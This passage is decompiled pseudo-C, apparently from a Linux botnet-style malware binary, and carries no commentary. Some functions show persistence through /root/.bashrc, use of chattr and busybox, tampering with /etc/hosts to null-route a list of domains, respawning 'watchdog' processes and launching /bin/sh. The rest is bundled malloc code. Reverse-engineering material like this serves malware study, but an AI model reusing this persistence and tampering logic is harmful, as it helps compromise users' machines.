             (iVar2 = FUN_08092900(puVar1,2,uVar3,uVar3), uVar4 = extraout_ECX_05, iVar2 == 0)) {
            uVar4 = FUN_0805d7b4();
            puVar6 = local_1020;
            FUN_08096720(puVar6,0x1000,2,0x1000,"%s/.%s",puVar1,local_22dc,uVar4);
            iVar2 = FUN_0805b4d5();
            uVar4 = extraout_ECX_06;
            if (iVar2 != 0) goto LAB_080612f0;
          }
        }
        goto LAB_08061315;
      }
    }
LAB_080612f0:
    FUN_0806b070(&DAT_0819a9c0,0x1000,"%s",puVar6);
    FUN_08090a40();
    FUN_0805c6e2();
  }
LAB_08061315:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0806132e @ 0806132e ----
undefined4 FUN_0806132e(void)

{
  bool bVar1;
  undefined4 *puVar2;
  int iVar3;
  int ****ppppiVar4;
  int ****ppppiVar5;
  char *pcVar6;
  undefined4 uVar7;
  int iVar8;
  int ****extraout_ECX;
  int ****extraout_ECX_00;
  int ****extraout_ECX_01;
  int ****extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 extraout_EDX;
  undefined4 extraout_EDX_00;
  int ****extraout_EDX_01;
  int *****pppppiVar9;
  undefined **ppuVar10;
  undefined1 *puVar11;
  int *piVar12;
  int in_GS_OFFSET;
  undefined1 uVar13;
  char cVar14;
  byte bVar15;
  char cVar16;
  undefined8 uVar17;
  int ****local_20ac;
  int ****ppppiStack_20a8;
  int ****ppppiStack_20a4;
  int ****ppppiStack_20a0;
  int ****local_209c;
  int ****local_2098;
  int ****local_2094;
  int ****local_2090;
  undefined1 local_2088 [16];
  uint local_2078;
  int ****local_2030 [4];
  int ***local_2020 [1024];
  int ***local_1020 [1024];
  int local_20;
  
  bVar15 = 0;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  ppppiStack_20a4 = (int ****)0xfff;
  local_20ac = (int ****)0x81280bc;
  ppppiStack_20a8 = (int ****)&DAT_0819b9c0;
  iVar3 = FUN_08093570();
  if (0 < iVar3) {
    (&DAT_0819b9c0)[iVar3] = 0;
  }
  ppppiStack_20a4 = (int ****)0x8141c57;
  local_20ac = (int ****)&DAT_0819a9c0;
  ppppiStack_20a8 = (int ****)0x1000;
  ppppiStack_20a0 = (int ****)&DAT_0819b9c0;
  local_2098 = ppppiStack_20a4;
  FUN_0806b070();
  pcVar6 = (char *)ppppiStack_20a8;
  local_20ac = (int ****)&DAT_081989a0;
  ppppiStack_20a8 = (int ****)0x0;
  uVar17 = FUN_080934c0();
  local_2094 = (int ****)uVar17;
  if (local_2094 != (int ****)0xffffffff) {
    local_2090 = &DAT_0819dd40;
    while( true ) {
      local_2094 = (int ****)uVar17;
      if (*local_2090 == (int ***)0x0) break;
      ppppiStack_20a4 = (int ****)0x0;
      ppppiStack_20a8 = (int ****)0x0;
      local_20ac = local_2094;
      ppppiStack_20a0 = (int ****)(int)((ulonglong)uVar17 >> 0x20);
      FUN_08093310();
      ppppiVar5 = (int ****)*local_2090;
      local_20ac = ppppiVar5;
      ppppiStack_20a0 = (int ****)FUN_0808e9b0();
      if (ppppiStack_20a0 < (int ****)0x1000) {
        local_20ac = local_1020;
        ppppiVar4 = local_20ac;
        for (puVar11 = (undefined1 *)((int)ppppiStack_20a0 + 1); puVar11 != (undefined1 *)0x0;
            puVar11 = puVar11 + -1) {
          *(undefined1 *)ppppiVar4 = *(undefined1 *)ppppiVar5;
          ppppiVar5 = (int ****)((int)ppppiVar5 + (uint)bVar15 * -2 + 1);
          ppppiVar4 = (int ****)((int)ppppiVar4 + (uint)bVar15 * -2 + 1);
        }
        ppppiStack_20a8 = (int ****)0x2f;
        ppppiStack_20a4 = ppppiStack_20a0;
        local_209c = local_20ac;
        ppppiStack_20a0 = (int ****)thunk_FUN_08084480();
        if ((ppppiStack_20a0 != (int ****)0x0) && (ppppiStack_20a0 != local_209c)) {
          *(undefined1 *)ppppiStack_20a0 = 0;
          ppppiStack_20a8 = (int ****)local_2088;
          local_20ac = local_209c;
          ppppiStack_20a4 = ppppiStack_20a0;
          ppppiStack_20a0 = (int ****)FUN_080935d0();
          if ((ppppiStack_20a0 != (int ****)0x0) ||
             (ppppiStack_20a0 = (int ****)(local_2078 & 0xf000), ppppiStack_20a0 != (int ****)0x4000
             )) {
            local_20ac = local_1020;
            ppppiStack_20a8 = (int ****)0x1ed;
            ppppiStack_20a4 = ppppiStack_20a0;
            FUN_08093470();
          }
        }
      }
      ppppiStack_20a0 = (int ****)0x8061418;
      ppppiStack_20a0 = (int ****)FUN_0805a000();
      ppppiStack_20a4 = (int ****)0x1ed;
      ppppiStack_20a8 = (int ****)0x241;
      local_20ac = (int ****)*local_2090;
      uVar17 = FUN_080934c0();
      uVar7 = (undefined4)((ulonglong)uVar17 >> 0x20);
      pcVar6 = (char *)uVar17;
      ppppiVar5 = extraout_ECX;
      if ((int ****)pcVar6 != (int ****)0xffffffff) {
        while( true ) {
          ppppiStack_20a8 = local_2020;
          ppppiStack_20a4 = (int ****)0x1000;
          local_20ac = local_2094;
          ppppiStack_20a0 = ppppiVar5;
          ppppiVar4 = (int ****)FUN_08093540();
          if ((int)ppppiVar4 < 1) break;
          puVar11 = (undefined1 *)0x0;
          local_209c = ppppiVar4;
          do {
            ppppiStack_20a4 = (int ****)((int)local_209c - (int)puVar11);
            ppppiStack_20a8 = (int ****)((int)local_2020 + (int)puVar11);
            local_20ac = (int ****)pcVar6;
            ppppiStack_20a0 = ppppiVar4;
            ppppiVar4 = (int ****)FUN_08093a10();
            if ((int)ppppiVar4 < 1) {
              bVar1 = false;
              goto LAB_08061516;
            }
            puVar11 = puVar11 + (int)ppppiVar4;
            ppppiVar5 = extraout_ECX_00;
          } while ((int)puVar11 < (int)local_209c);
        }
        bVar1 = true;
LAB_08061516:
        local_20ac = (int ****)pcVar6;
        FUN_080929c0();
        uVar7 = extraout_EDX;
        if (bVar1) {
          if (DAT_08196320 == (int ***)0x0) {
            DAT_08196320 = *local_2090;
          }
          ppppiStack_20a0 = (int ****)0x8061542;
          FUN_0805a086();
          uVar7 = extraout_EDX_00;
        }
      }
      uVar17 = CONCAT44(uVar7,local_2094);
      local_2090 = local_2090 + 1;
    }
    local_20ac = local_2094;
    FUN_080929c0();
  }
  if (DAT_08196320 == (int ***)0x0) {
    DAT_08196320 = DAT_0819dd40;
  }
  ppppiStack_20a0 = (int ****)0x806157b;
  FUN_0805f5aa();
  ppppiStack_20a0 = (int ****)0x8061580;
  FUN_08060e6e();
  pppppiVar9 = &local_209c;
  if (DAT_08196320 != (int ***)0x0) {
    local_20ac = (int ****)&DAT_08198880;
    ppppiStack_20a4 = local_2098;
    ppuVar10 = &PTR_s__root__bashrc_0818e520;
    ppppiStack_20a8 = (int ****)0x100;
    ppppiStack_20a0 = (int ****)DAT_08196320;
    local_2090 = local_20ac;
    FUN_0806b070();
    local_20ac = (int ****)0x8143ae2;
    ppppiStack_20a4 = local_2090;
    ppppiStack_20a8 = local_2090;
    uVar17 = FUN_08096720(local_1020,0x200,2,0x200);
    while( true ) {
      ppppiStack_20a0 = (int ****)((ulonglong)uVar17 >> 0x20);
      local_2094 = (int ****)uVar17;
      local_20ac = (int ****)*ppuVar10;
      if (local_20ac == (int ****)0x0) break;
      ppppiStack_20a4 = (int ****)0x1a4;
      ppppiStack_20a8 = (int ****)0x441;
      local_20ac = (int ****)FUN_080934c0();
      if (local_20ac != (int ****)0xffffffff) {
        ppppiStack_20a4 = local_2094;
        ppppiStack_20a8 = local_1020;
        ppppiStack_20a0 = local_20ac;
        local_2098 = local_20ac;
        FUN_08093a10();
        local_20ac = local_2098;
        FUN_080929c0();
        local_20ac = extraout_EDX_01;
      }
      uVar17 = CONCAT44(local_20ac,local_2094);
      ppuVar10 = ppuVar10 + 1;
    }
    ppuVar10 = &PTR_s__usr_sbin_chattr_081911c0;
    ppppiVar5 = (int ****)local_2030;
    for (iVar3 = 4; iVar3 != 0; iVar3 = iVar3 + -1) {
      *ppppiVar5 = (int ***)*ppuVar10;
      ppuVar10 = ppuVar10 + (uint)bVar15 * -2 + 1;
      ppppiVar5 = ppppiVar5 + (uint)bVar15 * -2 + 1;
    }
    ppppiVar5 = (int ****)0x0;
    ppppiStack_20a0 = (int ****)local_2030;
    do {
      local_20ac = (int ****)*ppppiStack_20a0;
      if (local_20ac == (int ****)0x0) {
        pcVar6 = "/bin/busybox";
        ppppiStack_20a8 = (int ****)0x1;
        local_20ac = (int ****)pcVar6;
        ppppiStack_20a4 = ppppiStack_20a0;
        iVar3 = FUN_08092900();
        if (iVar3 != 0) goto LAB_08061697;
        break;
      }
      pcVar6 = (char *)(ppppiStack_20a0 + 1);
      ppppiStack_20a8 = (int ****)0x1;
      ppppiStack_20a4 = ppppiVar5;
      ppppiStack_20a0 = ppppiVar5;
      local_2094 = local_20ac;
      ppppiVar5 = (int ****)FUN_08092900();
      ppppiStack_20a0 = (int ****)pcVar6;
    } while (ppppiVar5 != (int ****)0x0);
    ppppiStack_20a0 = (int ****)0x8061697;
    FUN_0805d888();
LAB_08061697:
    pppppiVar9 = &local_209c;
    if (DAT_08198880 != '\0') {
      ppppiStack_20a0 = (int ****)0x80616a9;
      pcVar6 = (char *)FUN_08090a40();
      ppppiStack_20a0 = (int ****)0x80616b0;
      iVar3 = FUN_08090480();
      pppppiVar9 = &local_209c;
      if ((iVar3 < 1) && (pppppiVar9 = &local_209c, iVar3 != -1)) {
        ppppiStack_20a0 = (int ****)0x80616c4;
        FUN_080913c0();
        ppppiStack_20a8 = (int ****)0x8142c19;
        local_20ac = (int ****)0xf;
        ppppiStack_20a4 = extraout_ECX_01;
        ppppiStack_20a0 = extraout_ECX_01;
        FUN_080955a0();
        local_20ac = (int ****)0x0;
        do {
          local_2094 = local_20ac;
          FUN_080929c0();
          local_20ac = (int ****)((int)local_2094 + 1);
        } while (local_20ac != (int ****)0x40);
        while( true ) {
          do {
            local_20ac = (int ****)0x3c;
            FUN_080913e0();
            ppppiStack_20a8 = (int ****)0x0;
            local_20ac = (int ****)pcVar6;
            ppppiVar5 = (int ****)FUN_08069650();
          } while (ppppiVar5 == (int ****)0x0);
          ppppiStack_20a8 = (int ****)0x1;
          local_20ac = local_2090;
          ppppiStack_20a4 = ppppiVar5;
          ppppiStack_20a0 = ppppiVar5;
          iVar3 = FUN_08092900();
          if (iVar3 != 0) {
            local_20ac = (int ****)0x0;
            goto LAB_08061761;
          }
          ppppiStack_20a0 = (int ****)0x806172d;
          ppppiVar5 = (int ****)FUN_08090480();
          if (ppppiVar5 == (int ****)0x0) break;
          if (0 < (int)ppppiVar5) {
            pcVar6 = (char *)ppppiVar5;
          }
        }
        local_2030[1] = (int ****)0x0;
        local_2030[0] = local_2090;
        local_20ac = local_2090;
        ppppiStack_20a8 = (int ****)local_2030;
        ppppiStack_20a4 = extraout_ECX_02;
        ppppiStack_20a0 = extraout_ECX_02;
        FUN_0808ff90();
        local_20ac = (int ****)0x1;
LAB_08061761:
        pppppiVar9 = &local_20ac;
        FUN_0808fd10();
      }
    }
  }
  *(char **)((int)pppppiVar9 + -4) = pcVar6;
  *(char **)((int)pppppiVar9 + -8) = pcVar6;
  *(char **)((int)pppppiVar9 + -0xc) = "a";
  *(char **)((int)pppppiVar9 + -0x10) = "/etc/hosts";
  *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x806177b;
  iVar3 = FUN_08073250();
  if (iVar3 != 0) {
    piVar12 = &DAT_0819dcc0;
    ppppiVar5 = (int ****)"0.0.0.0 %s\n0.0.0.0 www.%s\n";
    while( true ) {
      iVar8 = *piVar12;
      piVar12 = piVar12 + 1;
      if (iVar8 == 0) break;
      *(int *)((int)pppppiVar9 + -0x10) = iVar8;
      *(int *)((int)pppppiVar9 + -0x14) = iVar8;
      *(int *****)((int)pppppiVar9 + -0x18) = ppppiVar5;
      *(undefined4 *)((int)pppppiVar9 + -0x1c) = 2;
      *(int *)((int)pppppiVar9 + -0x20) = iVar3;
      *(undefined4 *)((int)pppppiVar9 + -0x24) = 0x80617ad;
      local_2090 = ppppiVar5;
      FUN_080965b0();
      ppppiVar5 = local_2090;
    }
    *(int *)((int)pppppiVar9 + -0x10) = iVar3;
    *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x80617c1;
    FUN_08072c70();
  }
  local_2094 = (int ****)DAT_0819c9c0;
  *(undefined4 *)((int)pppppiVar9 + -4) = 0x80617d5;
  FUN_0805b8e4();
  puVar2 = DAT_081999a0;
  if (DAT_081999a0 != (undefined4 *)0x0) {
    *(undefined4 *)((int)pppppiVar9 + -4) = 0x80617e8;
    uVar7 = FUN_08090a30();
    puVar2[7] = 1;
    *puVar2 = uVar7;
    local_2090 = local_2020;
    *(undefined4 *)((int)pppppiVar9 + -4) = extraout_ECX_03;
    *(undefined4 *)((int)pppppiVar9 + -8) = 0xfff;
    *(int *****)((int)pppppiVar9 + -0xc) = local_2090;
    *(char **)((int)pppppiVar9 + -0x10) = "/proc/self/exe";
    *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x8061810;
    iVar3 = FUN_08093570();
    if (0 < iVar3) {
      *(undefined1 *)((int)local_2020 + iVar3) = 0;
      *(undefined1 **)((int)pppppiVar9 + -4) = &DAT_0819b9c0;
      *(char **)((int)pppppiVar9 + -8) = "%s";
      *(undefined4 *)((int)pppppiVar9 + -0xc) = 0x1000;
      *(int *****)((int)pppppiVar9 + -0x10) = local_1020;
      *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x8061842;
      FUN_0806b070();
      *(undefined4 *)((int)pppppiVar9 + -0xc) = 1;
      *(int *****)((int)pppppiVar9 + -0x10) = local_1020;
      *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x806184c;
      iVar3 = FUN_08092900();
      if (iVar3 != 0) {
        ppppiVar5 = local_2090;
        if (DAT_0819a9c0 != '\0') {
          ppppiVar5 = (int ****)&DAT_0819a9c0;
        }
        *(int *****)((int)pppppiVar9 + -4) = ppppiVar5;
        *(char **)((int)pppppiVar9 + -8) = "%s";
        *(undefined4 *)((int)pppppiVar9 + -0xc) = 0x1000;
        *(int *****)((int)pppppiVar9 + -0x10) = local_1020;
        *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x8061877;
        FUN_0806b070();
      }
      iVar3 = 0;
      puVar11 = (undefined1 *)pppppiVar9;
      do {
        *(undefined4 *)(puVar11 + -4) = 0x8061881;
        iVar8 = FUN_08090480();
        cVar16 = '\0';
        cVar14 = iVar8 < 0;
        uVar13 = iVar8 == 0;
        pppppiVar9 = (int *****)puVar11;
        if ((bool)uVar13) {
          cVar16 = SBORROW4((int)puVar11,0xc);
          cVar14 = (int)(puVar11 + -0xc) < 0;
          uVar13 = puVar11 == (undefined1 *)0xc;
          pppppiVar9 = (int *****)(puVar11 + -0x10);
          *(int *****)(puVar11 + -0x10) = local_2094;
          *(undefined4 *)(puVar11 + -0x14) = 0x806189d;
          iVar8 = FUN_0805d993();
        }
        if (!(bool)uVar13 && cVar16 == cVar14) {
          DAT_081999a0[iVar3 + 1] = iVar8;
        }
        iVar3 = iVar3 + 1;
        puVar11 = (undefined1 *)pppppiVar9;
      } while (iVar3 != 6);
      if (local_2094 != (int ****)0x0) {
        *(undefined4 *)((int)pppppiVar9 + -4) = 6;
        *(char **)((int)pppppiVar9 + -8) = "[SWARM] %d watchdogs spawned\n";
        *(undefined4 *)((int)pppppiVar9 + -0xc) = 2;
        *(undefined **)((int)pppppiVar9 + -0x10) = PTR_DAT_0819168c;
        *(undefined4 *)((int)pppppiVar9 + -0x14) = 0x80618d0;
        FUN_080965b0();
      }
    }
  }
  DAT_08198980 = 1;
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return 1;
  }
  *(undefined4 *)((int)pppppiVar9 + -4) = 0x80618ee;
  FUN_08096780();
}

// ---- FUN_0806a6a0 @ 0806a6a0 ----
uint FUN_0806a6a0(void)

{
  int iVar1;
  int iVar2;
  int *in_GS_OFFSET;
  bool bVar3;
  uint local_334;
  int local_330;
  undefined4 *local_32c;
  undefined4 *local_328;
  int local_324;
  undefined1 *local_320;
  undefined4 **local_31c;
  char *local_310;
  undefined *local_30c;
  undefined *local_308;
  undefined4 local_300;
  undefined1 local_2fc [128];
  uint local_27c [32];
  undefined4 local_1fc;
  uint local_1f8 [32];
  undefined4 local_178;
  undefined1 local_170 [336];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x806a6b0;
  local_20 = in_GS_OFFSET[5];
  local_334 = 0xffffffff;
  local_1fc = 1;
  local_178 = 0;
  local_1f8[1] = 0;
  local_1f8[0] = 0;
  LOCK();
  bVar3 = DAT_0819ede0 == 0;
  if (bVar3) {
    DAT_0819ede0 = 1;
  }
  UNLOCK();
  if (!bVar3) {
    FUN_0807a160(&DAT_0819ede0);
  }
  iVar1 = DAT_0819ede4 + 1;
  bVar3 = DAT_0819ede4 == 0;
  DAT_0819ede4 = iVar1;
  if (bVar3) {
    FUN_080693c0(2,&local_1fc,&DAT_0819eea0);
    FUN_080693c0(3,&local_1fc,&DAT_0819ee00);
  }
  iVar1 = DAT_0819ede0;
  LOCK();
  DAT_0819ede0 = 0;
  UNLOCK();
  if (1 < iVar1) {
    FUN_0807a240(&DAT_0819ede0);
  }
  local_1f8[0] = local_1f8[0] | 0x10000;
  FUN_080b1500(0,local_1f8,local_2fc);
  local_27c[1] = 0;
  local_27c[0] = (uint)(DAT_0819eea0 != 1) * 2;
  if (DAT_0819ee00 != 1) {
    local_27c[0] = local_27c[0] | 4;
  }
  FUN_080914e0(local_170);
  FUN_08091580(local_170,local_2fc);
  FUN_08091520(local_170,local_27c);
  FUN_08091560(local_170,0xc);
  local_310 = "sh";
  local_30c = &DAT_081447f9;
  local_308 = &DAT_081447fc;
  local_300 = 0;
  iVar1 = FUN_080914a0(&local_330,"/bin/sh",0,local_170,&local_310,DAT_081a14f4);
  FUN_080914d0(local_170);
  if (iVar1 == 0) {
    local_32c = &DAT_0819ee00;
    local_328 = &DAT_0819eea0;
    local_324 = local_330;
    local_31c = &local_32c;
    local_320 = &LAB_0806aa40;
    FUN_0807a080(&local_320);
    do {
      iVar2 = FUN_080928e0(local_330,&local_334,0);
      if (iVar2 != -1) break;
    } while (*(int *)(*in_GS_OFFSET + -0x10) == 4);
    if (local_330 != iVar2) {
      local_334 = 0xffffffff;
    }
    FUN_0807a0d0(&local_320);
  }
  else {
    local_334 = -(uint)(iVar1 - 0xbU < 2) | 0x7f00;
  }
  LOCK();
  bVar3 = DAT_0819ede0 == 0;
  if (bVar3) {
    DAT_0819ede0 = 1;
  }
  UNLOCK();
  if (!bVar3) {
    FUN_0807a160(&DAT_0819ede0);
  }
  DAT_0819ede4 = DAT_0819ede4 + -1;
  if (DAT_0819ede4 == 0) {
    FUN_080693c0(2,&DAT_0819eea0,0);
    FUN_080693c0(3,&DAT_0819ee00,0);
  }
  iVar2 = DAT_0819ede0;
  LOCK();
  DAT_0819ede0 = 0;
  UNLOCK();
  if (1 < iVar2) {
    FUN_0807a240(&DAT_0819ede0);
  }
  FUN_080b1500(2,local_2fc,0);
  if (iVar1 != 0) {
    *(int *)(*in_GS_OFFSET + -0x10) = iVar1;
  }
  if (local_20 != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return local_334;
}

// ---- FUN_08077c20 @ 08077c20 ----
void FUN_08077c20(int param_1)

{
  int iVar1;
  
  iVar1 = *(int *)(param_1 + 0x94);
  if (0x497 < iVar1 + 0xf7e706a0U) {
    FUN_08073e10();
  }
  (**(code **)(iVar1 + 0x20))();
  return;
}

// ---- FUN_0807c2b0 @ 0807c2b0 ----
int FUN_0807c2b0(void)

{
  uint uVar1;
  int iVar2;
  int in_GS_OFFSET;
  
  FUN_08090a30(0x807c2bb);
  FUN_08095750();
  uVar1 = (**(code **)(in_GS_OFFSET + 0x10))();
  iVar2 = 0;
  if (0xfffff000 < uVar1) {
    iVar2 = -uVar1;
  }
  return iVar2;
}

// ---- FUN_0807f9c0 @ 0807f9c0 ----
void __regparm3 FUN_0807f9c0(undefined4 *param_1,uint param_2)

{
  int iVar1;
  undefined4 *puVar2;
  int *piVar3;
  uint uVar4;
  uint uVar5;
  undefined4 *puVar6;
  uint uVar7;
  int iVar8;
  int *piVar9;
  int iVar10;
  int in_GS_OFFSET;
  uint local_38;
  char local_21;
  int local_20;
  undefined4 uStack_14;
  
  uVar5 = DAT_081916e4;
  uStack_14 = 0x807f9cb;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  if (0xffff < param_2) {
    if (param_1 == &DAT_08191740) {
      if (DAT_081916e0 <= (*(uint *)(DAT_08191748 + 4) & 0xfffffff8)) {
        if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
          FUN_0807f8c0();
          return;
        }
        goto LAB_0807fe1d;
      }
    }
    else {
      piVar3 = (int *)param_1[2];
      puVar2 = (undefined4 *)((uint)piVar3 & 0xfff00000);
      if ((undefined4 *)*puVar2 != param_1) {
        FUN_080691e0("heap->ar_ptr == av","malloc.c",0x11c2,"_int_free_maybe_trim");
      }
      if (piVar3 == puVar2 + 6) {
        iVar10 = DAT_081916e4 + 0x10;
        puVar6 = puVar2;
        do {
          puVar2 = (undefined4 *)puVar6[1];
          iVar8 = puVar2[2] + -8;
          uVar7 = (int)puVar2 + iVar8 & 0xf;
          piVar9 = (int *)((iVar8 - uVar7) + (int)puVar2);
          if (piVar9[1] != 1) {
            FUN_080691e0("chunksize_nomask (p) == (0 | PREV_INUSE)","arena.c",0x228,"heap_trim");
          }
          piVar9 = (int *)((int)piVar9 - *piVar9);
          iVar8 = uVar7 + (piVar9[1] & 0xfffffff8U);
          if (0x1e < iVar8 + 7U) {
            FUN_080691e0("new_size > 0 && new_size < (long) (2 * MINSIZE)","arena.c",0x22b,
                         "heap_trim");
          }
          uVar7 = iVar8 + 8;
          if (((piVar9[1] & 1U) == 0) && (uVar7 = uVar7 + *piVar9, 0xffffe < uVar7 - 1)) {
            FUN_080691e0("new_size > 0 && new_size < max_size","arena.c",0x22e,"heap_trim");
          }
          if ((0x100000 - puVar2[2]) + uVar7 < (uint)(iVar10 + puVar6[4])) {
            uVar7 = piVar3[1];
            puVar2 = puVar6;
            break;
          }
          param_1[0x109] = param_1[0x109] - puVar6[2];
          if (DAT_081a0ff4 == puVar6 + 0x40000) {
            DAT_081a0ff4 = (undefined4 *)0x0;
          }
          FUN_08094bc0(puVar6,0x100000);
          piVar3 = piVar9;
          if ((*(byte *)(piVar9 + 1) & 1) == 0) {
            piVar3 = (int *)((int)piVar9 - *piVar9);
            FUN_0807ec80();
          }
          if ((uVar7 + (int)piVar3 & puVar2[4] - 1) != 0) {
            FUN_080691e0("((unsigned long) ((char *) p + new_size) & (heap->pagesize - 1)) == 0",
                         "arena.c",0x23d,"heap_trim");
          }
          if (uVar7 + (int)piVar3 != puVar2[2] + (int)puVar2) {
            FUN_080691e0("((char *) p + new_size) == ((char *) heap + heap->size)","arena.c",0x23f,
                         "heap_trim");
          }
          param_1[2] = piVar3;
          uVar7 = uVar7 | 1;
          piVar3[1] = uVar7;
          puVar6 = puVar2;
        } while (piVar3 == puVar2 + 6);
      }
      else {
        uVar7 = piVar3[1];
      }
      uVar7 = uVar7 & 0xfffffff8;
      if ((((DAT_081916e0 <= uVar7) && (uVar4 = uVar7 - 0x11, -1 < (int)uVar4)) && (uVar5 < uVar4))
         && ((uVar5 = -puVar2[4] & uVar4 - uVar5, uVar5 != 0 &&
             (iVar10 = puVar2[2] - uVar5, 0x17 < iVar10)))) {
        if ((int)DAT_081916c0 < 0) {
          local_38 = DAT_08191ec8;
          DAT_081916c0 = DAT_08191ec8;
          if (DAT_08191ec8 == 0) {
            iVar8 = FUN_08093d70("/proc/sys/vm/overcommit_memory",0x80000);
            if (-1 < iVar8) {
              iVar1 = FUN_08093e70(iVar8,&local_21,1);
              if (0 < iVar1) {
                local_38 = (uint)(local_21 == '2');
              }
              DAT_081916c0 = local_38;
              FUN_08093a90(iVar8);
            }
            if (DAT_081916c0 == 0) goto LAB_0807fbe6;
          }
LAB_0807fccd:
          iVar8 = FUN_08094a40((int)puVar2 + iVar10,uVar5,0,0x32,0xffffffff,0);
          if (iVar8 == -1) goto LAB_0807fb60;
          puVar2[3] = iVar10;
        }
        else {
          if (DAT_081916c0 != 0) goto LAB_0807fccd;
LAB_0807fbe6:
          FUN_080949f0((int)puVar2 + iVar10,uVar5,4);
        }
        puVar2[2] = iVar10;
        param_1[0x109] = param_1[0x109] - uVar5;
        piVar3[1] = uVar7 - uVar5 | 1;
      }
    }
  }
LAB_0807fb60:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
LAB_0807fe1d:
  FUN_08096780();
}

// ---- FUN_08081630 @ 08081630 ----
int FUN_08081630(void)

{
  int iVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  int *in_GS_OFFSET;
  
  if (in_GS_OFFSET[3] == 0) {
    iVar2 = FUN_08080ab0();
    if (iVar2 != 0) {
      if ((*(uint *)(iVar2 + -4) & 2) != 0) {
        return iVar2;
      }
      if ((*(uint *)(iVar2 + -4) & 4) == 0) {
        return iVar2;
      }
      if (*(undefined4 **)(iVar2 - 8U & 0xfff00000) == &DAT_08191740) {
        return iVar2;
      }
      FUN_080691e0("!victim || chunk_is_mmapped (mem2chunk (victim)) || &main_arena == arena_for_chunk (mem2chunk (victim))"
                   ,"malloc.c",0xcb6,"__libc_malloc2");
    }
LAB_0808170e:
    iVar2 = 0;
  }
  else {
    piVar3 = *(int **)(*in_GS_OFFSET + -0x24);
    if (piVar3 == (int *)0x0) {
      piVar3 = (int *)FUN_0807f100();
      iVar2 = FUN_08080ab0();
      if (iVar2 != 0) goto LAB_08081702;
      if (piVar3 != (int *)0x0) goto LAB_080816f0;
LAB_0808170a:
      if (iVar2 == 0) goto LAB_0808170e;
    }
    else {
      LOCK();
      iVar2 = *piVar3;
      if (iVar2 == 0) {
        *piVar3 = 1;
      }
      UNLOCK();
      if (iVar2 != 0) {
        FUN_0807a160(piVar3);
      }
      iVar2 = FUN_08080ab0();
      if (iVar2 == 0) {
LAB_080816f0:
        piVar3 = (int *)FUN_0807f6e0();
        iVar2 = FUN_08080ab0();
LAB_08081702:
        if (piVar3 != (int *)0x0) {
          LOCK();
          iVar1 = *piVar3;
          *piVar3 = 0;
          UNLOCK();
          if (1 < iVar1) {
            FUN_0807a240(piVar3);
          }
        }
        goto LAB_0808170a;
      }
      LOCK();
      iVar1 = *piVar3;
      *piVar3 = 0;
      UNLOCK();
      if (1 < iVar1) {
        FUN_0807a240(piVar3);
      }
    }
    if ((*(uint *)(iVar2 + -4) & 2) == 0) {
      if ((*(uint *)(iVar2 + -4) & 4) == 0) {
        piVar4 = &DAT_08191740;
      }
      else {
        piVar4 = *(int **)(iVar2 - 8U & 0xfff00000);
      }
      if (piVar4 != piVar3) {
        FUN_080691e0("!victim || chunk_is_mmapped (mem2chunk (victim)) || ar_ptr == arena_for_chunk (mem2chunk (victim))"
                     ,"malloc.c",0xccc,"__libc_malloc2");
      }
    }
  }
  return iVar2;
}

// ---- FUN_08081cb0 @ 08081cb0 ----
undefined4 * __regparm3 FUN_08081cb0(uint param_1)

{
  int iVar1;
  undefined4 *puVar2;
  uint uVar3;
  int *piVar4;
  int *piVar5;
  uint uVar6;
  int *piVar7;
  int *in_GS_OFFSET;
  int *local_24;
  
  if (in_GS_OFFSET[3] == 0) {
    uVar6 = DAT_08191748[1] & 0xfffffff8;
    piVar4 = &DAT_08191740;
    piVar7 = DAT_08191748;
  }
  else {
    piVar4 = *(int **)(*in_GS_OFFSET + -0x24);
    if (piVar4 == (int *)0x0) {
      piVar5 = (int *)FUN_0807f100();
      uVar6 = 0;
      piVar7 = piVar5;
      if (piVar5 == (int *)0x0) goto LAB_08081ce7;
    }
    else {
      LOCK();
      iVar1 = *piVar4;
      if (iVar1 == 0) {
        *piVar4 = 1;
      }
      UNLOCK();
      piVar5 = piVar4;
      if (iVar1 != 0) {
        FUN_0807a160(piVar4);
      }
    }
    piVar7 = (int *)piVar5[2];
    uVar6 = piVar7[1] & 0xfffffff8;
    piVar4 = piVar5;
    if ((piVar5 != &DAT_08191740) &&
       (uVar3 = (((uint)piVar7 & 0xfff00000) + *(int *)(((uint)piVar7 & 0xfff00000) + 0xc)) -
                (int)piVar7, uVar6 < uVar3)) {
      uVar6 = uVar3;
    }
  }
LAB_08081ce7:
  puVar2 = (undefined4 *)FUN_08080ab0();
  if (puVar2 == (undefined4 *)0x0) {
    if (in_GS_OFFSET[3] == 0) {
      return (undefined4 *)0x0;
    }
    if (piVar4 == (int *)0x0) {
      return (undefined4 *)0x0;
    }
    piVar4 = (int *)FUN_0807f6e0();
    puVar2 = (undefined4 *)FUN_08080ab0();
    if (piVar4 != (int *)0x0) {
      LOCK();
      iVar1 = *piVar4;
      *piVar4 = 0;
      UNLOCK();
      if (1 < iVar1) {
        FUN_0807a240(piVar4);
      }
    }
    if (puVar2 == (undefined4 *)0x0) {
      return (undefined4 *)0x0;
    }
LAB_08081eda:
    uVar3 = puVar2[-1];
LAB_08081d40:
    local_24 = puVar2 + -2;
    if ((uVar3 & 2) != 0) {
LAB_08081e80:
      if (DAT_081a1004 == 0) {
        return puVar2;
      }
      goto LAB_08081f44;
    }
  }
  else {
    uVar3 = puVar2[-1];
    if ((uVar3 & 2) != 0) {
      if ((in_GS_OFFSET[3] != 0) && (piVar4 != (int *)0x0)) {
LAB_08081d24:
        LOCK();
        iVar1 = *piVar4;
        *piVar4 = 0;
        UNLOCK();
        if (1 < iVar1) {
LAB_08081f60:
          FUN_0807a240(piVar4);
          goto LAB_08081eda;
        }
        uVar3 = puVar2[-1];
